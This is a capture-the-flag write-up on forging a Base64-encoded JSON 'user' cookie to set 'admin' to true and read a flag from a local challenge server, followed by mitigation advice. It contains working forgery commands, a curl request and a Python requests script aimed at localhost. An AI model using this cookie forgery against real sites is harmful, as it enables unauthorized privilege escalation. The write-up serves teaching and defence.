# Writeup — *Cookie Monster* (Client-side Cookie Tampering)

## Summary

**Vulnerability:** Client-side trust — the application stores authentication/authorization data in a cookie named `user` as a Base64-encoded JSON blob and uses that blob directly to decide admin privileges.
**Impact:** Low-cost privilege escalation: anyone who can modify their cookie can set `admin: true` and access the admin page to retrieve the flag.
**Root cause:** Sensitive authorization data is stored on the client and not validated or signed by the server.

---

## Vulnerability Walkthrough (concise)

1. Visit the site and use the login form to create a session (any username).
2. Inspect cookies in the browser (DevTools → Application → Cookies). Locate the `user` cookie.
3. Decode the cookie value from Base64 to reveal JSON containing `username` and `admin` fields (or similar).
4. Edit the JSON so `"admin": true`, re-encode using the same Base64 format, replace the cookie value in the browser, and reload the site or visit `/admin`.
5. The server reads the modified cookie, sees `admin: true`, and returns the flag.

---

## Repro Steps (commands & examples)

### 1. Inspect the cookie

* In Chrome: DevTools → Application → Storage → Cookies → select host → find `user`.
* Example cookie value (Base64):
  `eyJ1c2VybmFtZSI6ICJndWVzdCIsICJhZG1pbiI6IGZhbHNlfQ==`

### 2. Decode the cookie (command line)

```bash
# replace COOKIE_VALUE with the actual cookie value
echo 'eyJ1c2VybmFtZSI6ICJndWVzdCIsICJhZG1pbiI6IGZhbHNlfQ==' | base64 --decode
# Output:
# {"username": "guest", "admin": false}
```

> If the base64 data is URL-safe (`-` and `_`) use `base64 --decode --ignore-garbage` or an online tool that supports URL-safe Base64.

### 3. Modify the JSON

Change:

```json
{"username": "guest", "admin": false}
```

to:

```json
{"username": "guest", "admin": true}
```

### 4. Re-encode the JSON

Make sure no newline or trailing spaces are added. Use `-n` (no newline) when echoing.

```bash
echo -n '{"username":"guest","admin":true}' | base64
# Output: eyJ1c2VybmFtZSI6Imd1ZXN0IiwiYWRtaW4iOnRydWV9
```

### 5. Replace cookie in browser

* DevTools → Application → Cookies → select host → double-click `user` value → paste the new Base64 string → press Enter.
* Alternatively, use a proxy (Burp) to intercept responses and modify `Set-Cookie`, or send requests with the modified cookie using curl/requests:

```bash
# Using curl to fetch /admin with forged cookie
curl -s -b "user=eyJ1c2VybmFtZSI6Imd1ZXN0IiwiYWRtaW4iOnRydWV9" http://localhost:5000/admin
```

### 6. Retrieve the flag

Reload the site or visit `/admin`. The server will parse the cookie and, seeing `admin:true`, display the flag:

```
flag{dont_trust_client_side_data}
```

(Flag text depends on the challenge deployment; substitute what your server shows.)

---

## Demo (Python snippet)

```python
import requests
HOST = "http://localhost:5000"
forged_cookie = "eyJ1c2VybmFtZSI6Imd1ZXN0IiwiYWRtaW4iOnRydWV9"

s = requests.Session()
s.cookies.set("user", forged_cookie, domain="localhost")
r = s.get(HOST + "/admin")
print(r.status_code)
print(r.text)
```

---

## Why this is insecure

* **Client-controlled data:** The server accepts an unauthenticated, client-provided JSON object and relies on its `admin` field to authorize access.
* **No integrity protection:** The cookie is only Base64-encoded (not encrypted or signed). Base64 is reversible and provides no tamper protection.
* **Authorization enforced client-side:** The server should enforce roles and authorization from server-side state or signed tokens, not from raw client data.

---

## Mitigation & Fixes

1. **Do not store authorization-sensitive data client-side.** Keep roles on the server (database/session store) or use signed tokens.
2. **Use signed tokens** (e.g., properly-signed JWTs with correct key handling) if you must store claims client-side. Verify signatures and do not accept unsigned or tampered tokens.
3. **Server-side sessions:** Use secure, server-owned session identifiers (session cookie = opaque random ID) and store user state (role, permissions) server-side.
4. **Input validation & integrity:** If encoding structured data in cookies, ensure integrity using HMAC or signatures and verify them server-side before trusting contents.
5. **Secure cookie attributes:** Set `HttpOnly`, `Secure`, `SameSite` where appropriate (won’t protect against tampering, but reduces other risks).
6. **Logging & monitoring:** Detect suspicious cookie changes or unusual privilege escalations.

---

